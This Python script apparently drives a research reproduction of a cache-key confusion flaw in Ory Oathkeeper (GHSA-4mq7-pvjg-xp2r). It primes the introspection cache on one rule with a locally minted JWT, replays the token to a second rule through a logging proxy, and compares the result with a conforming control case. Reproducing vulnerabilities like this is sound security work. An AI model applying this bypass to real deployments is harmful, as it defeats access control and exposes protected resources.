#!/usr/bin/env python3
"""nr8 - one run against a running Ory Oathkeeper (GHSA-4mq7-pvjg-xp2r, cache-key confusion).
Reconstruction (**): the access token is a locally-signed RS256 JWT (throwaway key).

  cell=attack     : mint a token whose jti starts 'attack' (introspection server A accepts it, B rejects it).
                    prime the cache on ruleA (direct, introspects at A), then PRESENT the same token to ruleB
                    THROUGH the MSC Logger proxy. Affected: cache confusion serves it; fixed: ruleB introspects
                    at B, which rejects -> denied.
  cell=conforming : mint a token whose jti starts 'confB' (server B accepts it), PRESENT it to ruleB through
                    the proxy (no priming). Served on both releases.

Only the presentation to ruleB goes through the Logger proxy. The priming request to ruleA is direct.
The JWT never reaches a repository file; the run aborts if it is in events.jsonl.
usage: oathkeeper_run.py <scratch> <jar> <model.json> <out dir> <proxy base> <keyfile> <cell> <ua port>"""
import json, os, socket, subprocess, sys, time
import urllib.error, urllib.parse, urllib.request

MINT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "mint.py")
AUD = "oathkeeper-rs"
ISS_A = "http://issuer-a"
ISS_B = "http://issuer-b"


def mint(key, iss, sub):
    p = subprocess.run([sys.executable, "-I", MINT, key, iss, AUD, sub], capture_output=True)
    if p.returncode != 0:
        raise SystemExit("mint: " + p.stderr.decode())
    return p.stdout.decode().strip()


def direct(url, bearer):
    req = urllib.request.Request(url, headers={"Authorization": "Bearer " + bearer}, method="GET")
    op = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    try:
        r = op.open(req, timeout=25); return r.status
    except urllib.error.HTTPError as e:
        return e.code


def config(host, ua):
    return {"protocol": "OIDC", "sessionId": "nr8-oathkeeper", "webapp": "", "eventLog": "events.jsonl",
            "keepAnomalous": True, "defaultSource": "User-Agent", "listeners": {str(ua): "Client"},
            "endpoints": [{"actor": "RS", "host": host, "path": "/b"}],
            "labels": [{"label": "ResourceRequest", "generic": "Request", "path": "/b"}],
            "metadata": ["error", "WWW-Authenticate"],
            "presentedTokens": {"bearer": True, "cookies": [], "headers": [], "params": [], "actors": ["RS"], "jwks": []}}


def port_open(p):
    s = socket.socket(); s.settimeout(0.3)
    try:
        s.connect(("127.0.0.1", p)); return True
    except OSError:
        return False
    finally:
        s.close()


def main():
    scratch, jar, model, out, base, key, cell, ua = sys.argv[1:9]
    ua = int(ua)
    os.makedirs(out)
    host = base.split("//", 1)[1]
    json.dump(config(host, ua), open(os.path.join(out, "config.json"), "w"), indent=1)
    uniq = os.urandom(3).hex()
    summary = {"cell": cell, "reconstruction": True, "steps": []}

    if cell == "attack":
        tok = mint(key, ISS_A, "attack-" + uniq)
        st_prime = direct(base + "/a", tok)               # direct, not through proxy: primes the cache at server A
        summary["steps"].append(["PRIME GET /a (direct, Bearer attack token)", st_prime])
    else:
        tok = mint(key, ISS_B, "confB-" + uniq)

    log = open(os.path.join(scratch, "proxy-" + os.path.basename(out) + "-" + uniq + ".log"), "w")
    proxy = subprocess.Popen(["java", "-Xmx96m", "-cp", jar, "eu.fbk.msclogger.StandaloneProxy", "config.json"],
                             cwd=out, stdout=log, stderr=subprocess.STDOUT)
    try:
        for _ in range(150):
            if port_open(ua):
                break
            time.sleep(0.1)
        else:
            raise SystemExit("proxy did not start")
        op = urllib.request.build_opener(urllib.request.ProxyHandler({"http": f"http://127.0.0.1:{ua}"}))
        req = urllib.request.Request(base + "/b", headers={"Authorization": "Bearer " + tok}, method="GET")
        try:
            r = op.open(req, timeout=25); st = r.status
        except urllib.error.HTTPError as e:
            st = e.code
        summary["steps"].append(["GET /b (Bearer token, through proxy)", st])
        time.sleep(1.0)
    finally:
        proxy.terminate(); proxy.wait(timeout=20); log.close()
        json.dump(summary, open(os.path.join(out, "driver-summary.json"), "w"), indent=1)

    ev = open(os.path.join(out, "events.jsonl")).read()
    if tok and tok in ev:
        os.rename(os.path.join(out, "events.jsonl"), os.path.join(scratch, "LEAK-" + os.path.basename(out) + ".jsonl"))
        raise SystemExit("token in events.jsonl")
    subprocess.run(["java", "-cp", jar, "eu.fbk.msclogger.conformance.Checker", os.path.abspath(model),
                    "events.jsonl", "--json", "checker-report.json"], cwd=out,
                   stdout=subprocess.DEVNULL, stderr=subprocess.STDOUT)
    rep = json.load(open(os.path.join(out, "checker-report.json")))[0]
    print(os.path.basename(out), summary["steps"][-1], sorted({v["code"] for v in rep.get("violations", [])}), flush=True)


if __name__ == "__main__":
    main()
